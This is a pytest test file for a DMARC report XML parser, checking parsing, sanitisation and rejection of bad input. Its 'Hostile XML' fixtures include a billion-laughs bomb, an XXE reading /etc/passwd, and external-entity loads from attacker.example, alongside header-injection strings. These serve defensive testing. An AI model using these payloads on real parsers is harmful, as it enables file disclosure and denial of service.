from __future__ import annotations

from collections.abc import Callable
from datetime import UTC, datetime, timedelta

import pytest
from parsing_samples import BEGIN, END, STYLES, gz, record, report, style, zipped

from dmarc_parser.config import Limits
from dmarc_parser.models import (
    Alignment,
    AlignResult,
    Disposition,
    DkimAuth,
    DkimResult,
    OverrideReason,
    SpfAuth,
    SpfResult,
)
from dmarc_parser.parsing import RejectCode, ReportRejected, parse_attachment, parse_xml, xmlreport
from dmarc_parser.parsing.xmlreport import MAX_CHILDREN, sanitize_text

LIMITS = Limits()
ENCODINGS: dict[str, Callable[[bytes], bytes]] = {
    "xml": lambda b: b,
    "gzip": gz,
    "zip": lambda b: zipped(data=b),
}


def rejected(xml: bytes, limits: Limits = LIMITS) -> ReportRejected:
    with pytest.raises(ReportRejected) as info:
        parse_xml(xml, limits)
    return info.value


def code(xml: bytes, limits: Limits = LIMITS) -> RejectCode:
    return rejected(xml, limits).code


# --------------------------------------------------------------------------
# Realistic samples in every encoding
# --------------------------------------------------------------------------


@pytest.mark.parametrize("encoding", sorted(ENCODINGS))
@pytest.mark.parametrize("name", sorted(STYLES))
def test_styles_parse_in_all_encodings(name: str, encoding: str) -> None:
    xml = style(name)
    parsed = parse_attachment(
        ENCODINGS[encoding](xml), filename="r", content_type="application/octet-stream",
        limits=LIMITS,
    )  # fmt: skip
    assert parsed.xml == xml
    r = parsed.report
    assert r.date_begin == datetime.fromtimestamp(BEGIN, UTC)
    assert r.date_end == datetime.fromtimestamp(END, UTC)
    assert r.date_begin.tzinfo is UTC
    assert r.policy.domain == "example.com"
    assert r.records
    assert all(rec.header_from == "example.com" for rec in r.records)


def test_google_details() -> None:
    r = parse_xml(style("google"), LIMITS)
    assert r.org_name == "google.com"
    assert r.org_email == "noreply-dmarc-support@google.com"
    assert r.report_id == "12345678901234567890"
    assert r.policy.p is Disposition.NONE and r.policy.sp is Disposition.NONE
    assert r.policy.pct == 100
    assert r.message_count == 15
    first, second = r.records
    assert first.source_ip == "209.85.220.41"
    assert first.dkim_auth == (DkimAuth("example.com", DkimResult.PASS, "google"),)
    assert first.spf_auth == (SpfAuth("example.com", SpfResult.PASS, None),)
    assert first.dmarc_pass
    assert second.source_ip == "2001:db8::1"  # canonical IPv6
    assert second.dkim_auth == ()
    assert second.spf_auth == (SpfAuth("spoofer.example.net", SpfResult.SOFTFAIL),)
    assert not second.dmarc_pass


def test_microsoft_details() -> None:
    r = parse_xml(style("microsoft"), LIMITS)
    assert r.org_name == "Enterprise Outlook"
    p = r.policy
    assert (p.domain, p.p, p.sp, p.pct) == ("example.com", Disposition.QUARANTINE,
                                            Disposition.REJECT, 50)  # fmt: skip
    assert p.adkim is Alignment.STRICT and p.aspf is Alignment.RELAXED
    (rec,) = r.records
    assert rec.disposition is Disposition.QUARANTINE
    assert rec.reasons == (OverrideReason("local_policy", "arc=pass"),)
    assert rec.envelope_to == "contoso.com"
    assert rec.envelope_from == "bounces.example.com"
    assert [d.selector for d in rec.dkim_auth] == ["selector1", "selector2"]
    assert rec.spf_auth == (SpfAuth("bounces.example.com", SpfResult.FAIL, "mfrom"),)


def test_dmarc_org_namespace_details() -> None:
    r = parse_xml(style("dmarc_org_ns"), LIMITS)
    assert r.policy.domain == "example.com"  # trailing dot stripped
    assert r.policy.p is Disposition.REJECT
    assert r.records[0].dkim_auth[0].result is DkimResult.PERMERROR


def test_dmarcbis_details() -> None:
    r = parse_xml(style("bis"), LIMITS)
    assert r.policy.p is Disposition.QUARANTINE
    assert r.policy.sp is Disposition.NONE
    assert r.policy.pct == 100  # absent in DMARCbis
    (rec,) = r.records
    assert rec.disposition is Disposition.NONE
    assert rec.dkim_aligned is AlignResult.PASS
    assert rec.spf_aligned is AlignResult.FAIL
    assert rec.spf_auth == (SpfAuth("mail.example.com", SpfResult.NONE, "helo"),)


def test_whitespace_and_order_tolerated() -> None:
    rec = (
        "<record>\n<identifiers>\n <header_from>\n Example.com. \n</header_from></identifiers>"
        "<row><policy_evaluated><spf> fail </spf><dkim>\tpass</dkim>"
        "<disposition>none</disposition></policy_evaluated>"
        "<count> 9 </count><source_ip> 192.0.2.10 </source_ip></row><unknown><x/></unknown>"
        "</record>"
    )
    r = parse_xml(
        report(records=[rec], metadata_extra="<extra><deep><er>1</er></deep></extra>"), LIMITS
    )
    (got,) = r.records
    assert (got.source_ip, got.count, got.header_from) == ("192.0.2.10", 9, "example.com")
    assert got.dkim_auth == () and got.spf_auth == ()


def test_first_singleton_wins() -> None:
    xml = report(org_name="First</org_name><org_name>Second")
    assert parse_xml(xml, LIMITS).org_name == "First"


def test_now_parameter_bounds_dates() -> None:
    past = datetime(2015, 6, 1, tzinfo=UTC)
    b = int(past.timestamp())
    xml = report(begin=b, end=b + 3600)
    assert parse_xml(xml, LIMITS, now=past).date_begin == past
    with pytest.raises(ReportRejected):
        parse_xml(report(), LIMITS, now=past)


# --------------------------------------------------------------------------
# Tolerant handling
# --------------------------------------------------------------------------


def test_zero_count_record_dropped() -> None:
    r = parse_xml(report(records=[record(count="0"), record(ip="192.0.2.2")]), LIMITS)
    assert [x.source_ip for x in r.records] == ["192.0.2.2"]


def test_only_zero_count_records_rejected() -> None:
    err = rejected(report(records=[record(count="0")]))
    assert err.code is RejectCode.INVALID_FIELD and "record" in err.message


def test_no_records_rejected() -> None:
    assert code(report(records=[])) is RejectCode.INVALID_FIELD


def test_auth_results_absent_or_multiple() -> None:
    auth = (
        "<auth_results>"
        "<dkim><domain>a.example</domain><result>pass</result></dkim>"
        "<dkim><domain>b.example</domain><result>HARDFAIL</result></dkim>"
        "<dkim><domain>c.example</domain><result>weird</result></dkim>"
        "<dkim><domain>not a domain</domain><result>pass</result></dkim>"
        "<dkim><result>pass</result></dkim>"
        "<dkim><domain>d.example</domain></dkim>"
        "<spf><domain>e.example</domain><result>hardfail</result><scope>bogus</scope></spf>"
        "<spf><domain></domain><result>pass</result></spf>"
        "<spf><domain>f.example</domain><result>temperr</result><scope>mfrom</scope></spf>"
        "</auth_results>"
    )
    r = parse_xml(report(records=[record(auth=auth), record(auth=None)]), LIMITS)
    first, second = r.records
    assert first.dkim_auth == (
        DkimAuth("a.example", DkimResult.PASS),
        DkimAuth("b.example", DkimResult.FAIL),
    )
    assert first.spf_auth == (
        SpfAuth("e.example", SpfResult.FAIL, None),
        SpfAuth("f.example", SpfResult.TEMPERROR, "mfrom"),
    )
    assert second.dkim_auth == () and second.spf_auth == ()


def test_identifiers_tolerance() -> None:
    rec = record(
        header_from="user@Example.com",
        identifiers_extra="<envelope_from>bounce@mail.example.com</envelope_from>"
        "<envelope_to>not valid!</envelope_to>",
    )
    (got,) = parse_xml(report(records=[rec]), LIMITS).records
    assert got.header_from == "example.com"
    assert got.envelope_from == "mail.example.com"
    assert got.envelope_to is None


def test_empty_envelope_from_is_none() -> None:
    rec = record(identifiers_extra="<envelope_from></envelope_from>")
    (got,) = parse_xml(report(records=[rec]), LIMITS).records
    assert got.envelope_from is None


def test_idn_domain_converted() -> None:
    (got,) = parse_xml(report(records=[record(header_from="bücher.example")]), LIMITS).records
    assert got.header_from == "xn--bcher-kva.example"


def test_invalid_idn_domain_rejected() -> None:
    err = rejected(report(records=[record(header_from="bücher..example")]))
    assert err.code is RejectCode.INVALID_FIELD and "header_from" in err.message


def test_underscore_labels_allowed() -> None:
    auth = "<auth_results><dkim><domain>_dk.example.com</domain><result>pass</result></dkim>"
    auth += "</auth_results>"
    (got,) = parse_xml(report(records=[record(auth=auth)]), LIMITS).records
    assert got.dkim_auth[0].domain == "_dk.example.com"


def test_reasons() -> None:
    extra = (
        "<reason><type>Forwarded</type></reason>"
        "<reason><type></type><comment>dropped: no type</comment></reason>"
        "<reason><type>other</type><comment>  multi\n line  </comment></reason>"
    )
    (got,) = parse_xml(report(records=[record(evaluated_extra=extra)]), LIMITS).records
    assert got.reasons == (OverrideReason("forwarded"), OverrideReason("other", "multi line"))


def test_policy_defaults_and_aliases() -> None:
    xml = report(
        policy="<domain>example.com</domain><p>REJECT</p><sp></sp><pct></pct>"
        "<adkim>Strict</adkim><aspf>relaxed</aspf>"
    )
    p = parse_xml(xml, LIMITS).policy
    assert (p.p, p.sp, p.pct) == (Disposition.REJECT, None, 100)
    assert (p.adkim, p.aspf) == (Alignment.STRICT, Alignment.RELAXED)


def test_fractional_epoch_tolerated() -> None:
    r = parse_xml(report(begin=f"{BEGIN}.0", end=f" {END} "), LIMITS)
    assert r.date_begin == datetime.fromtimestamp(BEGIN, UTC)


def test_reporter_errors_sanitised_and_capped() -> None:
    errors = "".join(f"<error>problem\r\n {i}</error>" for i in range(30))
    r = parse_xml(report(metadata_extra=errors + "<error> </error>"), LIMITS)
    assert len(r.errors) == xmlreport.MAX_REPORTER_ERRORS
    assert r.errors[0] == "problem 0"


def test_free_text_sanitised() -> None:
    hostile = "Evil&#x202E;Corp&#13;&#10;Bcc: x@y&#x200B;&#x9;&#x7F;&#x85;\u2028end"
    r = parse_xml(report(org_name=hostile, report_id="  id\t\t1  "), LIMITS)
    assert r.org_name == "EvilCorp Bcc: x@y end"
    assert r.report_id == "id 1"


def test_free_text_truncated() -> None:
    limits = Limits(max_text_length=10)
    r = parse_xml(report(org_name="x" * 50, report_id="y" * 5000), limits)
    assert r.org_name == "x" * 10 and r.report_id == "y" * 10


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        ("plain", "plain"),
        ("a\x00b\x1bc", "abc"),
        ("‮rtl‬", "rtl"),
        ("  lots   of \t space\r\n", "lots of space"),
        ("private", "private"),
        ("", ""),
    ],
)
def test_sanitize_text(value: str, expected: str) -> None:
    assert sanitize_text(value, 100) == expected


def test_sanitize_text_no_trailing_space_after_truncation() -> None:
    assert sanitize_text("abc def", 4) == "abc"


# --------------------------------------------------------------------------
# Hostile XML
# --------------------------------------------------------------------------

BILLION_LAUGHS = b"""<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
 <!ENTITY lol9 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<feedback>&lol9;</feedback>"""

XXE = b"""<?xml version="1.0"?>
<!DOCTYPE feedback [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<feedback><report_metadata><org_name>&xxe;</org_name></report_metadata></feedback>"""

EXTERNAL_DTD = b"""<?xml version="1.0"?>
<!DOCTYPE feedback SYSTEM "http://attacker.example/evil.dtd">
<feedback/>"""

PARAMETER_ENTITY = b"""<?xml version="1.0"?>
<!DOCTYPE feedback [<!ENTITY % remote SYSTEM "http://attacker.example/x"> %remote;]>
<feedback/>"""

PLAIN_DOCTYPE = b"<!DOCTYPE feedback><feedback/>"


@pytest.mark.parametrize(
    "xml", [BILLION_LAUGHS, XXE, EXTERNAL_DTD, PARAMETER_ENTITY, PLAIN_DOCTYPE]
)
@pytest.mark.parametrize("encoding", sorted(ENCODINGS))
def test_forbidden_xml(xml: bytes, encoding: str) -> None:
    with pytest.raises(ReportRejected) as info:
        parse_attachment(ENCODINGS[encoding](xml), filename="", content_type="", limits=LIMITS)
    assert info.value.code is RejectCode.XML_FORBIDDEN


@pytest.mark.parametrize(
    "xml",
    [
        b"<feedback>",
        b"<feedback><a></b></feedback>",
        b"<feedback>&undefined;</feedback>",
        b"<feedback/><second/>",
        b"<   ",
        b"<feedback>\xff\xfe</feedback>",
        b"<x:feedback/>",  # unbound prefix
        style("google")[:-30],
    ],
)
def test_malformed(xml: bytes) -> None:
    err = rejected(xml)
    assert err.code is RejectCode.XML_MALFORMED
    assert "line" in err.message


def test_unknown_encoding() -> None:
    err = rejected(b"<?xml version='1.0' encoding='x-unknown'?><feedback/>")
    assert err.code is RejectCode.XML_MALFORMED and "encoding" in err.message


def test_depth_limit() -> None:
    deep = b"<feedback>" + b"<a>" * 50 + b"</a>" * 50 + b"</feedback>"
    assert code(deep) is RejectCode.XML_LIMITS


def test_very_deep_nesting_is_stopped_early() -> None:
    deep = b"<feedback>" + b"<a>" * 1_000_000  # never closed; stopped at depth 13
    assert code(deep) is RejectCode.XML_LIMITS


def test_element_flood() -> None:
    limits = Limits(max_xml_elements=1000)
    flood = b"<feedback>" + b"<x/>" * 5000 + b"</feedback>"
    assert code(flood, limits) is RejectCode.XML_LIMITS


def test_element_flood_default_limit_stops_parsing() -> None:
    limits = Limits(max_xml_elements=200_000)
    flood = b"<feedback>" + b"<x/>" * 1_000_000 + b"</feedback>"
    assert code(flood, limits) is RejectCode.XML_LIMITS


def test_too_many_retained_children() -> None:
    auth = "<auth_results>" + "<spf/>" * (MAX_CHILDREN + 1) + "</auth_results>"
    assert code(report(records=[record(auth=auth)])) is RejectCode.XML_LIMITS


def test_overlong_text_is_rejected_for_strict_fields() -> None:
    err = rejected(report(records=[record(header_from="a" * 100_000 + ".com")]))
    assert err.code is RejectCode.INVALID_FIELD
    assert "too long" in err.message and len(err.message) < 200


def test_overlong_text_in_optional_fields_is_dropped() -> None:
    long = "a" * 100_000
    auth = f"<auth_results><dkim><domain>{long}</domain><result>pass</result></dkim>"
    auth += f"<spf><domain>x.example</domain><result>pass</result><scope>{long}</scope></spf>"
    auth += f"<spf><domain>y.example</domain><result>{long}</result></spf></auth_results>"
    (got,) = parse_xml(report(records=[record(auth=auth)]), LIMITS).records
    assert got.dkim_auth == ()
    assert got.spf_auth == (SpfAuth("x.example", SpfResult.PASS, None),)


# --------------------------------------------------------------------------
# Not DMARC / record counts
# --------------------------------------------------------------------------


@pytest.mark.parametrize(
    "xml",
    [
        b"<html><body>hi</body></html>",
        b'<?xml version="1.0"?><tlsrpt/>',
        b'<feedbacks xmlns="http://dmarc.org/dmarc-xml/0.1"/>',
    ],
)
def test_not_dmarc(xml: bytes) -> None:
    assert code(xml) is RejectCode.NOT_DMARC


def test_root_name_in_message_is_sanitised() -> None:
    err = rejected(b"<evil" + b"x" * 500 + b"/>")
    assert err.code is RejectCode.NOT_DMARC
    assert len(err.message) < 120


def test_too_many_records() -> None:
    limits = Limits(max_records=3)
    xml = report(records=[record(ip=f"192.0.2.{i}") for i in range(4)])
    assert code(xml, limits) is RejectCode.TOO_MANY_RECORDS
    xml = report(records=[record(ip=f"192.0.2.{i}") for i in range(3)])
    assert len(parse_xml(xml, limits).records) == 3


# --------------------------------------------------------------------------
# Invalid fields
# --------------------------------------------------------------------------

YEAR_2009 = int(datetime(2009, 12, 31, tzinfo=UTC).timestamp())
FAR_FUTURE = int((datetime.now(UTC) + timedelta(days=5)).timestamp())


@pytest.mark.parametrize(
    ("xml", "field"),
    [
        (report(org_name=""), "org_name"),
        (report(org_name="&#x202E;&#x200B;"), "org_name"),
        (report(report_id="  "), "report_id"),
        (report(begin="yesterday"), "date_range.begin"),
        (report(begin=""), "date_range.begin"),
        (report(begin=-5), "date_range.begin"),
        (report(begin=YEAR_2009), "date_range.begin"),
        (report(end=FAR_FUTURE), "date_range.end"),
        (report(end=10**13), "date_range.end"),
        (report(begin=END, end=BEGIN), "date_range"),
        (report(begin=END - 40 * 86400), "date_range"),
        (report(policy="<p>none</p>"), "policy_published.domain"),
        (report(policy="<domain>-bad-.example</domain><p>none</p>"), "policy_published.domain"),
        (report(policy="<domain>localhost</domain><p>none</p>"), "policy_published.domain"),
        (report(policy="<domain>example.com</domain>"), "policy_published.p"),
        (report(policy="<domain>example.com</domain><p>monitor</p>"), "policy_published.p"),
        (
            report(policy="<domain>example.com</domain><p>none</p><sp>bogus</sp>"),
            "policy_published.sp",
        ),
        (
            report(policy="<domain>example.com</domain><p>none</p><pct>101</pct>"),
            "policy_published.pct",
        ),
        (
            report(policy="<domain>example.com</domain><p>none</p><pct>-1</pct>"),
            "policy_published.pct",
        ),
        (
            report(policy="<domain>example.com</domain><p>none</p><adkim>x</adkim>"),
            "policy_published.adkim",
        ),
        (report(records=[record(ip="999.1.1.1")]), "source_ip"),
        (report(records=[record(ip="fe80::1%eth0")]), "source_ip"),
        (report(records=[record(ip="")]), "source_ip"),
        (report(records=[record(count="-1")]), "count"),
        (report(records=[record(count="1.5")]), "count"),
        (report(records=[record(count=str(10**9 + 1))]), "count"),
        (report(records=[record(disposition="pass")]), "disposition"),
        (report(records=[record(dkim="softfail")]), "policy_evaluated.dkim"),
        (report(records=[record(spf="")]), "policy_evaluated.spf"),
        (report(records=[record(header_from="")]), "header_from"),
        (report(records=[record(header_from="not a domain")]), "header_from"),
        (report(records=["<record><identifiers/></record>"]), "row"),
        (
            report(
                records=[
                    "<record><row><source_ip>192.0.2.1</source_ip><count>1</count></row></record>"
                ]
            ),
            "policy_evaluated",
        ),
        (
            report(
                records=[record().replace("<identifiers>", "<x>").replace("</identifiers>", "</x>")]
            ),
            "identifiers",
        ),
        (b"<feedback><policy_published/></feedback>", "report_metadata"),
        (b"<feedback><report_metadata/></feedback>", "date_range"),
    ],
)
def test_invalid_field(xml: bytes, field: str) -> None:
    err = rejected(xml)
    assert err.code is RejectCode.INVALID_FIELD
    assert field in err.message


def test_missing_policy_published() -> None:
    xml = report().replace(b"<policy_published>", b"<x>").replace(b"</policy_published>", b"</x>")
    err = rejected(xml)
    assert err.code is RejectCode.INVALID_FIELD and "policy_published" in err.message


def test_count_bounds() -> None:
    (got,) = parse_xml(report(records=[record(count=str(10**9))]), LIMITS).records
    assert got.count == 10**9


def test_invalid_field_message_is_safe() -> None:
    hostile = "1.2.3.4&#13;&#10;Subject: pwned&#x85;[31m&#x202E;" + "A" * 500
    err = rejected(report(records=[record(ip=hostile)]))
    assert err.code is RejectCode.INVALID_FIELD
    assert "record 1.source_ip" in err.message
    assert all(" " <= ch <= "~" for ch in err.message)
    assert len(err.message) < 150
    assert "\r" not in str(err) and "\n" not in str(err)


def test_unexpected_error_is_wrapped(monkeypatch: pytest.MonkeyPatch) -> None:
    def boom(self: object, node: object, index: int) -> None:
        raise KeyError("internal")

    monkeypatch.setattr(xmlreport._Fields, "record", boom)
    err = rejected(report())
    assert err.code is RejectCode.XML_MALFORMED
    assert "KeyError" in err.message
